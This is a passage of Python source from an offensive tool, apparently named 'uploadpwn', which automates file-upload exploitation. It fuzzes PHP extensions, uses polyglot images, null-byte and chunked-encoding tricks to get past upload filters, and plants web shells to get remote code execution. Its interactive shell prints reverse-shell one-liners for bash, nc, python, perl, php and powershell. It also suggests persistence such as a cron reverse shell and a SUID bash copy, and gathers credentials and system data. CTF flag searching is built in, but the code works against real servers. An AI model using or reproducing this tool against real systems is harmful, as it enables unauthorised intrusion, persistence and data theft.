#  INTERACTIVE WEBSHELL
# ═══════════════════════════════════════════════════════════════════════════════

class WebShell:
    def __init__(self, session, shell_url, cmd_param="cmd", disc=None):
        self.session = session
        self.shell_url = shell_url
        self.cmd_param = cmd_param
        self.d = disc
        self.history = []
        self.os_type = None

    def run(self, cmd):
        url = f"{self.shell_url}?{self.cmd_param}={quote(cmd)}"
        try:
            r = self.session.get(url, timeout=20)
            out = r.text.strip()
            # Strip magic bytes if present
            for magic in ["GIF89a;", "GIF89a", "\x89PNG\r\n\x1a\n", "%PDF"]:
                if out.startswith(magic):
                    out = out[len(magic):].lstrip(";\n\r ")
            return out
        except Exception as e:
            return f"[ERROR] {e}"

    def detect_os(self):
        out = self.run("echo %OS%")
        if "Windows" in out:
            self.os_type = "windows"
        else:
            self.os_type = "linux"
        return self.os_type

    def interactive(self, winning_file="", winning_shell="", winning_ct=""):
        print(f"""
{M}{BOLD}╔══════════════════════════════════════════════════════════════╗
║                   RCE CONFIRMED — SHELL ACTIVE               ║
╠══════════════════════════════════════════════════════════════╣
║  File     : {winning_file[:47]:<47}║
║  Shell    : {winning_shell[:47]:<47}║
║  CT       : {winning_ct[:47]:<47}║
║  URL      : {self.shell_url[:47]:<47}║
║  Param    : {self.cmd_param[:47]:<47}║
╚══════════════════════════════════════════════════════════════╝{W}

{Y}  Reproduction:{W}
  curl '{self.shell_url}?{self.cmd_param}=id'
""")

        info("Quick recon...")
        self.detect_os()

        if self.os_type == "windows":
            recon = [("whoami", "whoami"), ("hostname", "hostname"),
                     ("ipconfig", "ipconfig"), ("dir", "dir")]
        else:
            recon = [("whoami", "whoami"), ("id", "id"),
                     ("hostname", "hostname"), ("uname", "uname -a"),
                     ("pwd", "pwd")]

        for label, cmd in recon:
            out = self.run(cmd)
            print(f"  {G}{label:<12}{W}: {out[:120]}")

        print(f"""
{C}  Interactive WebShell{W}  (type !help for commands)
""")
        while True:
            try:
                cmd = input(f"{M}{BOLD}uploadpwn{W} {B}>{W} ").strip()
            except (KeyboardInterrupt, EOFError):
                print()
                break

            if not cmd:
                continue

            self.history.append(cmd)

            if cmd == "!exit":
                break
            elif cmd == "!help":
                print(f"""
{Y}  Built-in commands:{W}
    !read <path>           — read a file
    !ls <path>             — list directory
    !find <name>           — find files by name
    !download <path>       — save file locally
    !upload <local> <remote> — upload file to server
    !revshell <ip> <port>  — generate reverse shell one-liners
    !loot                  — auto-collect system info
    !flag                  — search for flags (CTF mode)
    !persist               — persistence suggestions
    !history               — command history
    !exit                  — exit webshell
    <anything>             — execute on target
""")
            elif cmd == "!history":
                for i, c in enumerate(self.history, 1):
                    print(f"  {DIM}{i:>3}  {c}{W}")

            elif cmd.startswith("!read "):
                path = cmd[6:].strip()
                out = self.run(f"cat {path}" if self.os_type != "windows" else f"type {path}")
                print(f"\n{G}--- {path} ---{W}\n{out}")

            elif cmd.startswith("!ls "):
                path = cmd[4:].strip()
                out = self.run(f"ls -la {path}" if self.os_type != "windows" else f"dir {path}")
                print(out)

            elif cmd.startswith("!find "):
                name = cmd[6:].strip()
                if self.os_type == "windows":
                    out = self.run(f'dir /s /b C:\\*{name}*')
                else:
                    out = self.run(f"find / -name '{name}' 2>/dev/null")
                print(out)

            elif cmd.startswith("!download "):
                path = cmd[10:].strip()
                out = self.run(f"base64 {path}")
                if out and "[ERROR]" not in out:
                    try:
                        data = base64.b64decode(out)
                        local = os.path.basename(path)
                        with open(local, "wb") as f:
                            f.write(data)
                        ok(f"Downloaded → {local} ({len(data)} bytes)")
                    except:
                        fail("b64 decode failed — file may be binary/large")
                        print(out[:500])
                else:
                    print(out)

            elif cmd.startswith("!revshell "):
                parts = cmd.split()
                if len(parts) >= 3:
                    ip, port = parts[1], parts[2]
                    print(f"""
{Y}Reverse Shell One-Liners:{W}
  bash:      bash -i >& /dev/tcp/{ip}/{port} 0>&1
  bash b64:  echo '{base64.b64encode(f"bash -i >& /dev/tcp/{ip}/{port} 0>&1".encode()).decode()}' | base64 -d | bash
  nc:        rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f
  python:    python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("{ip}",{port}));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'
  perl:      perl -e 'use Socket;$i="{ip}";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
  php:       php -r '$s=fsockopen("{ip}",{port});exec("/bin/sh -i <&3 >&3 2>&3");'
  powershell: $c=New-Object Net.Sockets.TCPClient('{ip}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write(([text.encoding]::ASCII.GetBytes($r)),0,$r.Length)}};$c.Close()

{G}Listener:{W}  nc -lvnp {port}
""")

            elif cmd == "!loot":
                if self.os_type == "windows":
                    loot_cmds = [
                        ("Whoami /priv", "whoami /priv"),
                        ("Systeminfo", "systeminfo"),
                        ("Users", "net user"),
                        ("Network", "ipconfig /all"),
                        ("Listening", "netstat -ano"),
                        ("Scheduled", "schtasks /query /fo LIST"),
                        ("Services", "wmic service list brief"),
                    ]
                else:
                    loot_cmds = [
                        ("OS", "cat /etc/os-release 2>/dev/null"),
                        ("Users", "cat /etc/passwd"),
                        ("Sudo", "sudo -l 2>/dev/null"),
                        ("SUID", "find / -perm -4000 2>/dev/null | head -20"),
                        ("Cron", "cat /etc/crontab 2>/dev/null; ls -la /etc/cron* 2>/dev/null"),
                        ("Network", "ip a 2>/dev/null || ifconfig"),
                        ("Listening", "ss -tlnp 2>/dev/null || netstat -tlnp"),
                        ("Env", "env"),
                        ("Writable", "find / -writable -type d 2>/dev/null | head -10"),
                        ("Capabilities", "getcap -r / 2>/dev/null"),
                        ("Running", "ps aux | head -30"),
                    ]
                for label, lcmd in loot_cmds:
                    out = self.run(lcmd)
                    if out and "[ERROR]" not in out:
                        print(f"\n{G}{BOLD}[{label}]{W}")
                        print(out[:600])

            elif cmd == "!flag":
                info("Searching for flags...")
                if self.os_type == "windows":
                    searches = [
                        'dir /s /b C:\\flag*',
                        'dir /s /b C:\\Users\\*flag*',
                        'findstr /si "HTB{\\|THM{\\|FLAG{\\|flag{" C:\\Users\\*.txt',
                    ]
                else:
                    searches = [
                        "cat /flag.txt 2>/dev/null",
                        "cat /root/flag.txt 2>/dev/null",
                        "find / -name 'flag*' -type f 2>/dev/null",
                        "find / -name '*.txt' -exec grep -l 'HTB{\\|THM{\\|FLAG{' {} + 2>/dev/null",
                        "cat /home/*/flag* 2>/dev/null",
                        "cat /home/*/user.txt 2>/dev/null",
                        "cat /root/root.txt 2>/dev/null",
                    ]
                for s in searches:
                    out = self.run(s)
                    if out and "[ERROR]" not in out and out.strip():
                        print(f"  {Y}★{W} {out[:300]}")
                        # Check for flag patterns
                        for pattern in [r'HTB\{[^}]+\}', r'THM\{[^}]+\}',
                                        r'FLAG\{[^}]+\}', r'flag\{[^}]+\}']:
                            flags = re.findall(pattern, out)
                            for flag in flags:
                                pwn(f"FLAG FOUND: {flag}")
                                if self.d:
                                    self.d.record_flag(flag)

            elif cmd == "!persist":
                print(f"""
{Y}Persistence Suggestions:{W}
  1. SSH key:     echo '<your pubkey>' >> ~/.ssh/authorized_keys
  2. Cron:        (crontab -l; echo '* * * * * /bin/bash -c "bash -i >& /dev/tcp/IP/PORT 0>&1"') | crontab -
  3. Web shell:   Already have one at {self.shell_url}
  4. SUID bash:   cp /bin/bash /tmp/.bash; chmod u+s /tmp/.bash (then /tmp/.bash -p)
  5. Service:     Create a systemd service that runs your payload
""")

            else:
                out = self.run(cmd)
                if out:
                    print(out)
                else:
                    print(f"{DIM}(no output){W}")


# ═══════════════════════════════════════════════════════════════════════════════
#  CORE ATTACK ENGINE
# ═══════════════════════════════════════════════════════════════════════════════

class UploadAttacker:
    def __init__(self, sm, upload_url, shell_dirs, cmd_param="cmd",
                 field="uploadFile", flag_path="/flag.txt", verbose=False,
                 disc=None, interactive=False, threads=5, delay=0,
                 server_type="all"):
        self.sm = sm
        self.upload_url = upload_url
        self.shell_dirs = list(shell_dirs)
        self.cmd_param = cmd_param
        self.field = field
        self.flag_path = flag_path
        self.verbose = verbose
        self.d = disc
        self.interactive = interactive
        self.threads = threads
        self.delay = delay
        self.server_type = server_type
        self.extra_fields = sm.find_upload_extra_fields() if sm else {}
        self.rce_found = False
        self._lock = threading.Lock()
        self.parser = ResponseParser()

    def upload(self, filename, content, content_type, extra_fields=None):
        """Core upload function. Returns (status, body, response)."""
        if self.delay:
            time.sleep(self.delay)
        files = {self.field: (filename, content, content_type)}
        data = {**self.extra_fields, **(extra_fields or {})}
        try:
            r = self.sm.session.post(self.upload_url, files=files,
                                     data=data, allow_redirects=True,
                                     timeout=self.sm.timeout)
            return r.status_code, r.text, r
        except Exception as e:
            return 0, str(e), None

    def upload_raw_multipart(self, filename, content, content_type,
                             raw_filename_bytes=None):
        """
        Send a raw multipart request with exact control over the
        Content-Disposition header. Used for raw null bytes, unicode, etc.
        """
        boundary = f"----WebKitFormBoundary{''.join(random.choices(string.ascii_letters + string.digits, k=16))}"

        if raw_filename_bytes is None:
            raw_filename_bytes = filename.encode("utf-8")

        body = b""
        # Extra fields first
        for k, v in self.extra_fields.items():
            body += f"--{boundary}\r\n".encode()
            body += f'Content-Disposition: form-data; name="{k}"\r\n\r\n'.encode()
            body += f"{v}\r\n".encode()

        # File field with raw filename
        body += f"--{boundary}\r\n".encode()
        body += b'Content-Disposition: form-data; name="' + self.field.encode() + b'"; filename="'
        body += raw_filename_bytes
        body += b'"\r\n'
        body += f"Content-Type: {content_type}\r\n\r\n".encode()
        body += content
        body += f"\r\n--{boundary}--\r\n".encode()

        headers = {
            "Content-Type": f"multipart/form-data; boundary={boundary}",
        }
        try:
            r = self.sm.session.post(self.upload_url, data=body,
                                     headers=headers, timeout=self.sm.timeout)
            return r.status_code, r.text, r
        except Exception as e:
            return 0, str(e), None

    def upload_chunked(self, filename, content, content_type):
        """Upload using Transfer-Encoding: chunked to bypass size filters."""
        boundary = f"----WebKitFormBoundary{''.join(random.choices(string.ascii_letters + string.digits, k=16))}"

        body = b""
        for k, v in self.extra_fields.items():
            body += f"--{boundary}\r\n".encode()
            body += f'Content-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n'.encode()

        body += f"--{boundary}\r\n".encode()
        body += f'Content-Disposition: form-data; name="{self.field}"; filename="{filename}"\r\n'.encode()
        body += f"Content-Type: {content_type}\r\n\r\n".encode()
        body += content
        body += f"\r\n--{boundary}--\r\n".encode()

        # Build chunked encoding manually
        chunk_size = 256
        chunked_body = b""
        for i in range(0, len(body), chunk_size):
            chunk = body[i:i + chunk_size]
            chunked_body += f"{len(chunk):x}\r\n".encode() + chunk + b"\r\n"
        chunked_body += b"0\r\n\r\n"

        headers = {
            "Content-Type": f"multipart/form-data; boundary={boundary}",
            "Transfer-Encoding": "chunked",
        }
        # Remove Content-Length if present
        try:
            r = self.sm.session.post(self.upload_url, data=chunked_body,
                                     headers=headers, timeout=self.sm.timeout)
            return r.status_code, r.text, r
        except Exception as e:
            return 0, str(e), None

    def is_success(self, status, body):
        if status not in [200, 201, 302]:
            return False
        bad = ["only images", "not allowed", "invalid file", "blocked",
               "upload failed", "disallowed", "rejected", "invalid extension",
               "mime type", "forbidden", "error uploading", "file type not",
               "not permitted", "denied", "illegal", "unsupported file"]
        bl = body.lower()
        return not any(k in bl for k in bad)

    def _process_upload_response(self, filename, response_text, response_obj):
        """Parse upload response for renamed filename, paths, URLs."""
        if not response_text:
            return None

        # Try to extract server-assigned filename
        server_name = self.parser.extract_filename(response_text, filename)
        if server_name:
            debug(f"Server renamed: {filename} → {server_name}")
            if self.d:
                self.d.record_upload(filename, server_name)
            return server_name

        # Try to extract direct URL
        urls = self.parser.extract_url(response_text, self.sm.target)
        if urls:
            debug(f"Response contains URL: {urls[0]}")
            return urls[0]

        # Try to extract paths
        paths = self.parser.extract_upload_path(response_text)
        for p_item in paths:
            if p_item not in self.shell_dirs:
                web_path = "/" + p_item.lstrip("/")
                if not web_path.endswith("/"):
                    web_path = os.path.dirname(web_path) + "/"
                if web_path not in self.shell_dirs:
                    self.shell_dirs.append(web_path)
                    debug(f"New upload dir from response: {web_path}")

        # Check for error paths
        error_paths = self.parser.extract_error_paths(response_text)
        for ep in error_paths:
            if self.d:
                self.d.record_path(ep, "upload_response")

        return None

    def check_execution(self, filename, marker, server_filename=None):
        """
        Check if an uploaded file EXECUTES PHP by looking for the marker string
        in the GET response (without PHP tags around it).
        Returns (executes: bool, url: str) — the URL where it executed.
        Uses only priority dirs (top 5) for speed.
        """
        # Build filename candidates
        fns = [filename]
        if server_filename and server_filename != filename:
            fns.insert(0, server_filename)
        # Also try cleaned filename (server strips %00, %20, etc.)
        clean = filename.replace("%00", "").replace("\x00", "").replace("%20", "") \
                        .replace("%0a", "").replace("%0d%0a", "").replace("%0d", "")
        if clean not in fns:
            fns.append(clean)
        # For null-byte: server may store as everything before %00
        if "%00" in filename or "\x00" in filename:
            before_null = filename.split("%00")[0].split("\x00")[0]
            if before_null and before_null not in fns:
                fns.append(before_null)

        # Check only top dirs (discovered dirs are at front)
        check_dirs = self.shell_dirs[:5]

        for d in check_dirs:
            for fn in fns:
                url = f"{self.sm.target}{d}{fn}"
                try:
                    r = self.sm.session.get(url, timeout=6)
                    if r.status_code == 200:
                        body = r.text
                        # Strip magic bytes
                        for magic_str in ["GIF89a;", "GIF89a", "\x89PNG\r\n\x1a\n"]:
                            if body.startswith(magic_str):
                                body = body[len(magic_str):].lstrip(";\n\r ")
                        # Check: marker present AND PHP tags NOT present = executed
                        if marker in body and "<?php" not in body and "<?" not in body.split(marker)[0][-10:]:
                            return True, url
                except:
                    pass
        return False, ""

    def verify_rce(self, filename, server_filename=None, cmd="id",
                   extra_urls=None):
        """
        Verify RCE by accessing uploaded shell.
        Uses ThreadPoolExecutor for parallel directory/filename checking.
        """
        candidates = []

        # Add server-reported filename/URL
        if server_filename:
            if server_filename.startswith("http"):
                candidates.append(("__direct__", server_filename))
            else:
                candidates.append(("__name__", server_filename))

        # Original filename variants
        clean = re.sub(r'\.\.+[/\\]', '', os.path.basename(
            filename.replace("%00", "").replace("\x00", "").lstrip("./").lstrip("%2f")))
        for fn_candidate in list(dict.fromkeys([clean, filename, os.path.basename(filename)])):
            candidates.append(("__name__", fn_candidate))

        if extra_urls:
            for u in extra_urls:
                candidates.append(("__direct__", u))

        params = [self.cmd_param, "0", "c", "1", "exec", "x", "command"]

        # Build all URLs to check
        urls_to_check = []
        for d in self.shell_dirs:
            for ctype, cval in candidates:
                for param in params:
                    if ctype == "__direct__":
                        url = f"{cval}?{param}={cmd}"
                    else:
                        url = f"{self.sm.target}{d}{cval}?{param}={cmd}"
                    urls_to_check.append((url, param))

        # Check in parallel
        result = [None]
        result_lock = threading.Lock()

        def _check_url(url_param):
            url, param = url_param
            if result[0]:  # Already found
                return None
            try:
                r = self.sm.session.get(url, timeout=6)
                if r.status_code == 200 and r.text.strip():
                    text = r.text.strip()
                    for magic in ["GIF89a;", "GIF89a", "\x89PNG", "%PDF", "BM"]:
                        if text.startswith(magic):
                            text = text[len(magic):].lstrip(";\n\r ")
                    if any(x in text for x in
                           ["uid=", "root", "www-data", "/bin",
                            "/usr", "daemon", "/var", "nt authority",
                            "iis apppool", "groups="]):
                        with result_lock:
                            if not result[0]:
                                result[0] = (True, url.split("?")[0], param, text)
                        return result[0]
            except:
                pass
            return None

        max_workers = min(self.threads * 2, len(urls_to_check), 20)
        if max_workers < 1:
            max_workers = 1
        with ThreadPoolExecutor(max_workers=max_workers) as pool:
            futures = [pool.submit(_check_url, u) for u in urls_to_check]
            for f in as_completed(futures):
                if result[0]:
                    # Cancel remaining futures
                    for remaining in futures:
                        remaining.cancel()
                    break

        if result[0]:
            return result[0]
        return False, "", self.cmd_param, ""

    def launch_shell(self, filename, url, param, output, shell_variant, content_type):
        with self._lock:
            if self.rce_found:
                return
            self.rce_found = True

        pwn("RCE CONFIRMED!")
        print(f"""
{G}{BOLD}╔═══════════════════════════════════════════════════════════╗
║  ✓  SHELL IS LIVE                                         ║
╠═══════════════════════════════════════════════════════════╣
║  File   : {filename[:48]:<48}║
║  URL    : {url[:48]:<48}║
║  Param  : {param:<48}║
║  Shell  : {shell_variant:<48}║
║  CT     : {content_type[:48]:<48}║
╚═══════════════════════════════════════════════════════════╝{W}
  Output: {output[:200]}
""")
        if self.d:
            self.d.record_rce(filename, url, output, shell_variant, content_type)

        if self.interactive:
            ws = WebShell(self.sm.session, url, param, self.d)
            ws.interactive(filename, shell_variant, content_type)
        else:
            info(f"curl '{url}?{param}=id'")
            info("Run with --interactive for webshell")

    # ── SMART ATTACK — Probe-driven attack ordering ────────────────────────

    def smart_attack(self, probe_results, run_all=False, args=None):
        """
        Smart attack: probe → fuzz extensions for execution → shell → fallback modules.
        The core idea (from HTB): upload PHP hello-world, check if it EXECUTES,
        then upload real shell ONLY with executing extension.
        """
        info(f"{'─' * 50}")
        info("SMART ATTACK — Probe-driven attack ordering")
        info(f"{'─' * 50}")

        pr = probe_results or {}
        guidance = []

        # ── Prioritize discovered dirs ──
        # Move dirs that were actually found to the front of shell_dirs
        if self.d and self.d.steps:
            found_dirs = [s["detail"].split("/")[-2] + "/"
                          for s in self.d.steps
                          if s.get("category") == "dir_enum" and s.get("status") == "found"]
            for fd_entry in self.d.steps:
                if fd_entry.get("category") == "dir_enum" and fd_entry.get("status") == "found":
                    url_str = fd_entry["detail"]
                    # Extract path from URL
                    parsed = urlparse(url_str)
                    path = parsed.path
                    if path and path not in self.shell_dirs[:3]:
                        # Move to front
                        if path in self.shell_dirs:
                            self.shell_dirs.remove(path)
                        self.shell_dirs.insert(0, path)
                        info(f"Prioritized discovered dir: {path}")

        # ═══ PHASE 1: Extension Execution Fuzz (THE HTB APPROACH) ═══
        # Upload PHP hello-world with each extension, check which EXECUTE
        # This is the fastest and most reliable approach

        if not self.rce_found:
            result = self.attack_ext_execute_fuzz()
            if result and result[0]:
                return result

        # ═══ PHASE 2: .htaccess to enable execution ═══
        # If no extension executes PHP, try uploading .htaccess first
        if not self.rce_found:
            info("No extension executed PHP — trying .htaccess to enable execution...")
            self.attack_htaccess()
            if self.rce_found:
                return self._last_rce()

        # ═══ PHASE 3: Polyglots (valid images with embedded PHP) ═══
        if not self.rce_found:
            info("Trying polyglot images...")
            self.attack_png_polyglot()
            if not self.rce_found:
                self.attack_jpeg_polyglot()
            if not self.rce_found:
                self.attack_gif_polyglot()
            if self.rce_found:
                return self._last_rce()

        # ═══ PHASE 4: Character injection ═══
        if not self.rce_found:
            self.attack_char_injection()
            if self.rce_found:
                return self._last_rce()

        # ═══ PHASE 5: Full matrix (threaded, all combos) ═══
        if not self.rce_found:
            self.attack_matrix()
            if self.rce_found:
                return self._last_rce()

        # ═══ PHASE 6: Advanced techniques ═══
        if not self.rce_found:
            info("Phase 6: Advanced bypass techniques...")
            self.attack_raw_null_byte()
        if not self.rce_found:
            self.attack_boundary_confusion()
        if not self.rce_found:
            self.attack_chunked()
        if self.rce_found:
            return self._last_rce()

        # Server-specific
        techs = (self.d.server_info.get("technologies", []) if self.d else [])
        if not self.rce_found and any("IIS" in t or "ASP" in t for t in techs):
            self.attack_webconfig()
            if not self.rce_found:
                self.attack_iis_semicolon()
        if not self.rce_found and any("Java" in t for t in techs):
            self.attack_war_deploy()
        if self.rce_found:
            return self._last_rce()

        # ═══ PHASE 7: Last resort ═══
        if not self.rce_found:
            self.attack_race()
        if not self.rce_found:
            self.attack_lfi_chain()
        if self.rce_found:
            return self._last_rce()

        # ═══ Final guidance ═══
        print(f"\n{R}{BOLD}  No RCE achieved. Manual steps to try:{W}")
        print(f"    1. Check upload dir — use --svg-src upload.php to find it")
        print(f"    2. Inspect traffic: --proxy http://127.0.0.1:8080")
        print(f"    3. Try custom field: --field <name>")
        print(f"    4. Try --all for exhaustive scan")
        print(f"    5. Some servers need login first: --login /login.php --user admin --pass admin")
        print()

        return None, None

    def _last_rce(self):
        """Return the last RCE result from discovery."""
        if self.d and self.d.rce:
            r = self.d.rce[-1]
            return r["file"], r["url"]
        return None, None

    # ── MODULE: Extension Execution Fuzz (THE HTB APPROACH) ─────────────────

    def attack_ext_execute_fuzz(self, extensions=None):
        """
        The correct HTB approach:
        1. Upload PHP hello-world with each extension
        2. GET the uploaded file
        3. If response contains the OUTPUT (not PHP tags), that extension EXECUTES PHP
        4. Upload real shell ONLY with executing extension

        This is 100x more reliable than blind shell upload + uid= check.
        """
        info(f"{'─' * 50}")
        info("MODULE: Extension Execution Fuzz (upload → check execution)")
        info(f"{'─' * 50}")

        # Unique marker so we know it's our code executing
        marker = f"UPLOADPWN_{random.randint(100000,999999)}"
        test_content_plain = f"<?php echo '{marker}'; ?>".encode()
        test_content_gif = f"GIF89a;\n<?php echo '{marker}'; ?>".encode()

        # Build extension list
        if extensions:
            exts = extensions
        else:
            # Comprehensive PHP extension list (from SecLists web-extensions + extras)
            exts = [
                # ── Direct PHP extensions ──
                ".php", ".php2", ".php3", ".php4", ".php5", ".php6", ".php7",
                ".php8", ".pht", ".phtml", ".phar", ".phps", ".pgif", ".inc",
                ".hta", ".shtml", ".module",
                # ── Case variations ──
                ".PHP", ".Php", ".pHp", ".phP", ".PHp", ".PhP", ".pHP",
                ".PHTML", ".Phtml", ".pHtMl", ".Pht", ".PHT", ".Phar",
                # ── Double extensions (passes whitelist: ends with image) ──
                ".php.jpg", ".php.png", ".php.gif", ".php.jpeg",
                ".phtml.jpg", ".phtml.png", ".phtml.gif",
                ".pht.jpg", ".pht.png", ".pht.gif",
                ".phar.jpg", ".phar.png", ".phar.gif",
                ".php5.jpg", ".php5.png", ".php7.jpg",
                # ── Reverse double ext (Apache FilesMatch misconfiguration) ──
                ".jpg.php", ".png.php", ".gif.php", ".jpeg.php",
                ".jpg.phtml", ".png.phtml", ".gif.phtml",
                ".jpg.pht", ".png.pht", ".gif.pht",
                ".jpg.phar", ".png.phar", ".gif.phar",
                ".jpg.php5", ".png.php5", ".jpg.php7",
                # ── Null byte (PHP <5.4) ──
                ".php%00.jpg", ".php%00.png", ".php%00.gif",
                ".phtml%00.jpg", ".pht%00.jpg", ".phar%00.jpg",
                # ── Character injection between extensions ──
                ".php%20", ".php%0a", ".php.", ".php...",
                ".php%0a.jpg", ".php%0d%0a.jpg", ".php%09.jpg",
                ".php%20.jpg", ".php%20.png",
                ".phtml%20.jpg", ".phtml%0a.jpg",
                ".pht%20.jpg", ".pht%0a.jpg",
                # ── Trailing chars ──
                ".php%20", ".php%0a", ".php%00", ".php::$DATA",
                ".phtml%20", ".phtml%0a",
            ]
            # Deduplicate
            exts = list(dict.fromkeys(exts))

        # Use magic bytes if MIME filter was detected
        use_magic = self.d and self.d.filters.get("MIME/Magic-Byte Validation") == "present"

        # Determine which dirs to check (prioritize discovered dirs)
        priority_dirs = [d for d in self.shell_dirs
                         if any(kw in d.lower() for kw in
                                ["profile", "upload", "image", "avatar", "file"])]
        other_dirs = [d for d in self.shell_dirs if d not in priority_dirs]
        check_dirs = (priority_dirs + other_dirs)[:8]  # Limit to top 8

        info(f"Testing {len(exts)} extensions × {len(check_dirs)} dirs "
             f"(magic={'yes' if use_magic else 'no'}, marker={marker})")

        # Phase 1: Upload + immediately check execution for each extension
        executing_exts = []
        accepted_exts = []

        for i, ext in enumerate(exts):
            if self.rce_found:
                break
            if i % 10 == 0:
                progress(i, len(exts), "ExtFuzz")

            fn = f"test{ext}"
            content = test_content_gif if use_magic else test_content_plain
            ct = "image/gif" if use_magic else "image/jpeg"

            # Try upload
            has_null = '\x00' in fn
            try:
                if has_null or '%' in fn:
                    # Some filenames need raw multipart
                    status, body, resp = self.upload(fn, content, ct)
                else:
                    status, body, resp = self.upload(fn, content, ct)
            except:
                continue

            if not self.is_success(status, body):
                continue

            accepted_exts.append(ext)

            # Check if upload response itself contains the marker (rare but possible)
            if marker in body and "<?php" not in body:
                pwn(f"PHP EXECUTES in upload response! Extension: {ext}")
                executing_exts.append(ext)
                continue

            # Check if the uploaded file EXECUTES PHP
            server_name = self._process_upload_response(fn, body, resp)
            executes, exec_url = self.check_execution(fn, marker, server_name)
            if executes:
                pwn(f"PHP EXECUTES! Extension: {ext} → {exec_url}")
                executing_exts.append(ext)
                if self.d:
                    self.d.filter_bypassed("Extension Filter",
                        f"Extension {ext} executes PHP at {exec_url}")
                    self.d.record_vuln("PHP Execution",
                        f"Extension {ext} executes PHP code", "CRITICAL")

        print()  # Clear progress line

        ok(f"Accepted: {len(accepted_exts)} extensions | Executing: {len(executing_exts)} extensions")
        if accepted_exts:
            print(f"  {B}Accepted:{W} {', '.join(accepted_exts[:15])}")
        if executing_exts:
            print(f"  {G}{BOLD}EXECUTING PHP:{W} {', '.join(executing_exts)}")
        else:
            fail("No extensions execute PHP code")
            if accepted_exts:
                warn("Files uploaded but don't execute — try --htaccess or --polyglot")
                if self.d:
                    self.d.suggest(
                        f"Extensions accepted but don't execute PHP: {', '.join(accepted_exts[:10])}\n"
                        "  1. Try --htaccess to make accepted extensions execute PHP\n"
                        "  2. Try --polyglot for valid-image PHP polyglots\n"
                        "  3. Check if upload dir differs — use --svg-src upload.php")
            return None, None

        # Phase 2: Upload real shell with the EXECUTING extension
        info(f"Uploading real shells with executing extension(s)...")

        shells_to_try = [
            ("system", SHELLS_PHP["system"]),
            ("tiny", SHELLS_PHP["tiny"]),
            ("passthru", SHELLS_PHP["passthru"]),
            ("popen", SHELLS_PHP["popen"]),
            ("shell_exec", SHELLS_PHP["shell_exec"]),
        ]
        if use_magic:
            shells_to_try = [
                ("gif_system", SHELLS_PHP_MAGIC["gif_system"]),
                ("gif_tiny", SHELLS_PHP_MAGIC["gif_tiny"]),
                ("png_system", SHELLS_PHP_MAGIC["png_system"]),
                ("jpeg_system", SHELLS_PHP_MAGIC["jpeg_system"]),
            ] + shells_to_try

        for ext in executing_exts:
            for sname, sbytes in shells_to_try:
                if self.rce_found:
                    return self._last_rce()

                fn = f"shell{ext}"
                ct = "image/gif" if use_magic else "image/jpeg"
                s, b, resp = self.upload(fn, sbytes, ct)
                if not self.is_success(s, b):
                    continue

                ok(f"Shell uploaded: {fn} [{sname}]")
                server_name = self._process_upload_response(fn, b, resp)
                rce_ok, url, param, out = self.verify_rce(fn, server_name)
                if rce_ok:
                    self.launch_shell(fn, url, param, out, sname, ct)
                    return fn, url

        fail("Shells uploaded with executing extension but RCE verification failed")
        if self.d:
            self.d.suggest(
                "Shell uploaded with executing extension but couldn't verify RCE.\n"
                f"  Try manually: curl '{self.sm.target}{check_dirs[0]}shell{executing_exts[0]}?cmd=id'")
        return None, None

    # ── MODULE: Extension Bypass Matrix (Two-Phase Threaded) ────────────────

    def attack_matrix(self):
        """
        Two-phase threaded matrix:
          Phase 1: Fuzz all filenames with a hello-world PHP to find ACCEPTED extensions.
                   Uses ThreadPoolExecutor for speed. ~10x faster than testing shells.
          Phase 2: Only on accepted filenames, try real shells + verify RCE.
        """
        info(f"{'─' * 50}")
        info("MODULE: Extension Bypass Matrix (two-phase, threaded)")
        info(f"{'─' * 50}")

        filenames = gen_filenames(self.server_type)
        info(f"Phase 1: Fuzzing {len(filenames)} filenames for accepted extensions...")

        # Phase 1 — fuzz extensions with a harmless test payload
        # Use magic-byte hello-world so it passes MIME + CT filters
        test_payloads = [
            (b"GIF89a;\n<?php echo 'UPLOADPWN_OK'; ?>", "image/gif"),
            (b"\xff\xd8\xff\xe0<?php echo 'UPLOADPWN_OK'; ?>", "image/jpeg"),
            (b"\x89PNG\r\n\x1a\n<?php echo 'UPLOADPWN_OK'; ?>", "image/png"),
        ]

        accepted = []          # (filename, content_type) pairs that passed upload
        accepted_lock = threading.Lock()
        fuzz_count = [0]

        def _fuzz_one(fname):
            if self.rce_found:
                return
            for test_content, test_ct in test_payloads:
                if self.rce_found:
                    return
                if self.delay:
                    time.sleep(self.delay)
                try:
                    status, body, resp = self.upload(fname, test_content, test_ct)
                except:
                    continue
                with accepted_lock:
                    fuzz_count[0] += 1
                    if fuzz_count[0] % 50 == 0:
                        progress(fuzz_count[0], len(filenames), "Fuzz")
                if self.is_success(status, body):
                    with accepted_lock:
                        accepted.append((fname, test_ct, body, resp))
                    ok(f"ACCEPTED: {fname} [{test_ct}]", 2)
                    return  # One CT is enough for this filename

        max_w = min(self.threads, 15)
        with ThreadPoolExecutor(max_workers=max_w) as pool:
            futures = [pool.submit(_fuzz_one, fn) for fn in filenames]
            for f in as_completed(futures):
                if self.rce_found:
                    for rem in futures:
                        rem.cancel()
                    break
        print()  # clear progress line

        if not accepted:
            fail(f"Phase 1: 0/{len(filenames)} filenames accepted")
            if self.d:
                self.d.suggest("No filenames accepted. Try: --htaccess, --polyglot, --char-inject, or --race")
            return None, None

        ok(f"Phase 1: {len(accepted)}/{len(filenames)} filenames accepted")
        for a_fn, a_ct, _, _ in accepted[:20]:
            print(f"    {G}→{W} {a_fn}  [{a_ct}]")
        if len(accepted) > 20:
            print(f"    {DIM}... and {len(accepted) - 20} more{W}")

        # Phase 2 — upload real shells ONLY on accepted filenames
        info(f"Phase 2: Testing {len(accepted)} accepted filenames with real shells...")

        shells = {}
        if self.server_type in ("php", "all"):
            shells.update(SHELLS_PHP)
            shells.update(SHELLS_PHP_MAGIC)
        if self.server_type in ("asp", "all"):
            shells.update(SHELLS_ASP)
